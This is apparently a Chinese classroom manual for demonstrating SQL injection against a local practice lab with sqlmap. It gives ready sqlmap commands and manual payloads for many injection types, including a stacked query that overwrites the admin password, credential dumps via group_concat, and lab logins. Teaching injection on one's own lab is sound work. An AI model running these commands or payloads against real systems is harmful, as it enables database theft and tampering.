# 星辰OA × sqlmap 演示手册

> 面向课堂演示。命令在 `D:\pentest\sqlmap\sqlmap-master` 下逐关实测。
> 靶场地址：`http://sqli.com/challenge.php?c=Less-N`

---

## 零、演示前必做三件事

### 1. 挑战关先开演示模式（Less-54~65）

挑战关有 10 次请求上限，超了会 `DROP DATABASE` 重建，表名和密钥全换。
sqlmap 一关要发几十个请求，不关掉这个限制，演示到一半数据就没了。

```bat
echo 1 > app\data\demo_mode.flag
```

关闭：

```bat
del app\data\demo_mode.flag
```

### 2. 每关用独立 `--output-dir`，别用 `--flush-session`

`--flush-session` 会一次删掉几十个缓存文件，本机的安全策略会拦下来，
sqlmap 直接退出、什么都不测（日志里出现 `[safe-delete][SAFE_DELETE_BULK_CONFIRM_REQUIRED]`）。

改成每关一个目录：

```bat
--output-dir="C:\temp\sm\Less-32"
```

这样天然不会串缓存，也不会触发批量删除。

### 3. 清掉代理

Clash 等工具设了系统代理时，sqlmap 会读 `http_proxy`，访问 `127.0.0.1` 也绕一圈代理，
时间盲注的计时直接被毁。

```bat
set http_proxy=
set https_proxy=
```

---

## 一、通用铁律：`-p` 锁定参数

URL 里有两个参数：`c` 是关卡选择器，`id` 才是注入点。
不加 `-p`，sqlmap 会把 `c` 也拿去测，`c=Less-8'` 触发入口白名单校验 → `302` 回首页 → 全线失败。

**所有命令都写 `-p 参数名`。**

---

## 二、按关卡类型分类

### 类型 1：GET 注入 + union 回显（Less-1~7、23、25、25a、28a）

```bat
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-1&id=1" -p id --technique=BEU --batch --current-db --output-dir="C:\temp\sm\1"
```

**讲解要点**：

- sqlmap 先做 heuristic 判断，再逐个试闭合方式（`'`、`"`、`)`、`'))`）
- 回显位在第 2、3 列，可以对照手工注入的 `union select 1,2,3` 讲
- `--current-db` 只是热身，真正演示用 `-D security -T oa_employee --dump`

### 类型 2：布尔盲注（Less-8）

```bat
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-8&id=1" -p id --technique=B --string="会议预约已确认" --batch --current-db
```

**为什么必须加 `--string`**：真条件返回"会议预约已确认。"，假条件是空。
不指定判据，sqlmap 自己找的差异点可能落在导航栏等动态内容上。

### 类型 3：时间盲注（Less-9、10）

```bat
:: Less-9 单引号闭合
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-9&id=1" -p id --technique=T --time-sec=3 --batch

:: Less-10 双引号闭合，需要更高 level 才会试 "
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-10&id=1" -p id --technique=T --time-sec=3 --level=3 --risk=2 --dbms=mysql --batch
```

**讲解要点**：

- 这关真/假返回完全一样，只能靠 `SLEEP()` 的响应时间
- Less-10 是 `id="{$id}"`，闭合符是双引号，`--level=3` 才会去试
- 手工对照：`?id=1" and sleep(2)-- -` 约 2 秒，`?id=1" and 1=2-- -` 约 0.02 秒

### 类型 4：POST 登录（Less-11~16、34、37）

```bat
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-11" --data="uname=1&passwd=1" -p uname --technique=BEU --batch --current-db
```

`-u` 里不要带 `id=`，参数全放 `--data`；`-p` 指向真正注入的字段。

### 类型 5：POST 里注入点在密码栏（Less-17、42~45）

这几关账号栏做了转义，**注入点在密码栏**：

```bat
:: Less-17 新密码直接进 UPDATE
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-17" --data="uname=admin&passwd=1" -p passwd --technique=E --batch

:: Less-42~45 后台登录，支持堆叠
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-42" --data="login_user=admin&login_password=1" -p login_password --technique=S --batch
```

**讲解要点**：

- "过滤了一个参数就以为安全"的经典反例
- Less-17 会遇到 MySQL 1093 错误（不能在 UPDATE 同表子查询里读自己），绕过是套派生表
- Less-42 的 `mysqli_real_escape_string` 只保护了账号，密码是裸拼

### 类型 6：头部注入（Less-18）

```bat
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-18" --data="uname=admin&passwd=Xc@Admin2024" -p "User-Agent" --level=3 --technique=BEU --batch --current-db
```

**三个前提**：`--level=3`、`-p "User-Agent"` 大小写一致、账号密码必须正确（登录成功才会走到记录 UA 的 INSERT）。

演示完清表：`TRUNCATE security.uagents;`

### 类型 7：Cookie 注入（Less-20~22）

```bat
:: Less-20 明文 Cookie
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-20" --cookie="uname=1" -p uname --level=2 --technique=BEU --batch

:: Less-21/22 base64 Cookie
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-21" --cookie="uname=YWRtaW4=" -p uname --level=2 --technique=BEU --tamper=base64encode --batch
```

**讲解要点**：Cookie 客户端可控，服务端却常直接拼进 SQL；21/22 多了 base64 编解码，所以要 `--tamper=base64encode`。

### 类型 8：宽字节注入（Less-32~37）

```bat
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-32&id=1" -p id --technique=BEU --tamper=unmagicquotes --batch

:: POST 型宽字节（34、37）用 union 更稳
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-34" --data="uname=1&passwd=1" -p uname --technique=U --tamper=unmagicquotes --batch
```

**讲解要点**：`%df%27` 里的 `%df` 与反斜杠 `%5c` 合成一个合法 GBK 汉字，引号逃逸。
`--tamper=unmagicquotes` 就是自动把 `'` 换成 `%df'`。

### 类型 9：堆叠查询（Less-38~43）

```bat
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-38&id=1" -p id --technique=SU --level=3 --risk=2 --batch
```

**讲解要点**：

- 靠 `mysqli::multi_query`，能执行 `;UPDATE ...`、`;INSERT ...`
- 演示经典利用：`;UPDATE oa_employee SET password='pwned' WHERE username='admin'`
- **演示完必须恢复数据**，否则后续关卡登录全废

### 类型 10：ORDER BY 注入（Less-46~53）

```bat
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-46&sort=1" -p sort --level=3 --technique=BEU --batch
```

**讲解要点**：`ORDER BY` 后面不能用 union，要靠 `rand()`、`extractvalue`；sqlmap 需要 `--level=3` 才试这个位置。

### 类型 11：挑战关（Less-54~65）

```bat
echo 1 > app\data\demo_mode.flag
python sqlmap.py -u "http://sqli.com/challenge.php?c=Less-54&id=1" -p id --technique=BEU --batch --dbs
del app\data\demo_mode.flag
```

**注意**：单独用 `--technique=U` 会失败（heuristic 过不了），必须带 `B`。

**完整链路**：

```bat
python sqlmap.py -u "...&c=Less-54&id=1" -p id --technique=BEU --batch --dbs
python sqlmap.py -u "...&c=Less-54&id=1" -p id --technique=BEU --batch -D challenges --tables
python sqlmap.py -u "...&c=Less-54&id=1" -p id --technique=BEU --batch -D challenges -T <随机表名> --dump
```

---

## 三、sqlmap 打不动、必须手工演示的关

这些不是靶场坏了，而是**自动化工具的能力边界**，正好可以当教学点讲。

| 关卡 | 原因 | 手工 payload |
|---|---|---|
| Less-15、16 | 布尔盲注，`AND` 型 payload 因 `username='1'` 不存在而恒假，只有 `OR` 生效 | `uname=1' or 1=1#`（16 用 `1") or 1=1#`） |
| Less-19 | Referer 注入，需要真实登录态且头名精确匹配 | 手工改 Referer 头 |
| Less-24 | 二次注入，需要"注册→登录→改密"三步 | 注册 `admin'#`，登录后改密 |
| Less-26、26a、27、27a、28 | 强过滤（空格、注释、union/select），需要逐字符绕过 | `%a0` 替代空格、`UnIoN` 大小写混写 |
| Less-29、30、31 | HTTP 参数污染（HPP），同一个参数出现两次，sqlmap 不支持重复参数 | `?id=1&id=-1' union select ...` |
| Less-44、45 | 盲注型堆叠，无回显，需要 `--technique=ST` 手工调 | 手工 `;select sleep(3)-- -` |

---

## 四、换行分隔符的正确用法

### 现象

```sql
union select 1,2,group_concat(username,0x0a,password) from oa_employee
```

结果里 `admin` 和 `Xc@Admin2024` 之间有换行，但**行与行之间是逗号**：

```
admin\nXc@Admin2024,lina\nLn#Hr2023,wangfang\nWf$Fin2024,...
```

### 原因一：`group_concat` 的多参数形式用逗号连接

`group_concat(a, 0x0a, b)` 里，`SEPARATOR` 只作用于**行与行之间**，不作用于参数之间。

### 正确写法

```sql
-- 每条记录一行，字段之间用冒号
union select 1,2,group_concat(concat(username,0x3a,password) separator 0x0a) from oa_employee
```

结果：

```
admin:Xc@Admin2024
lina:Ln#Hr2023
wangfang:Wf$Fin2024
...
```

### 原因二：HTML 把换行当普通空白

`\n` 在 HTML 里默认被折叠成空格，所以页面上看起来"没换行"。
靶场的 `.result-value` / `.sys-note` / 表格单元格已加 `white-space: pre-wrap`，现在换行会真实显示。

在别的站点遇到同样问题，浏览器控制台执行：

```js
document.querySelectorAll('.result-value').forEach(e => e.style.whiteSpace = 'pre-wrap')
```

### 原因三：sqlmap 的 `--dump` 输出

`--dump` 默认存 CSV，字段里的换行会破坏表格结构。想看清晰的分行结果，用 `--sql-query`：

```bat
python sqlmap.py -u "..." -p id --batch --sql-query="select group_concat(concat(username,0x3a,password) separator 0x0a) from oa_employee"
```

---

## 五、常见报错对照表

| 现象 | 原因 | 处理 |
|---|---|---|
| 一直 `302 redirect` | sqlmap 在测 `c` 参数 | 加 `-p id` |
| `content is not stable` | 页面有动态内容（计数、时间） | 挑战关开演示模式；或用 `--string` 指定固定判据 |
| `all tested parameters do not appear to be injectable` | 参数锁错 / 缺 tamper / 缺 level | 查第三节表格，这类关可能本来就要手工 |
| payload 里出现上一关的 `c=Less-1` | session 缓存串了 | 用独立 `--output-dir` |
| 日志出现 `SAFE_DELETE_BULK_CONFIRM_REQUIRED` | `--flush-session` 一次删太多 | 改用 `--output-dir` |
| 时间盲注全部"不成立" | 代理拖慢、或 `--time-sec` 太小 | 清 `http_proxy`；`--time-sec=5` |
| 宽字节关全部被转义 | 缺 tamper | `--tamper=unmagicquotes` |
| 头部注入测不到 | level 不够 / 账号密码错 | `--level=3`；用 `admin` / `Xc@Admin2024` |
| 挑战关跑到一半表名变了 | 触发 10 次重置 | 开 `demo_mode.flag` |

---

## 六、演示后的数据恢复

```bat
:: 清 UA 记录
mysql -uroot -proot -e "TRUNCATE security.uagents;"

:: 删二次注入测试账号
mysql -uroot -proot -e "DELETE FROM security.oa_employee WHERE username LIKE '%#%';"

:: 重置挑战库：访问 http://sqli.com/setup.php 点重置
```
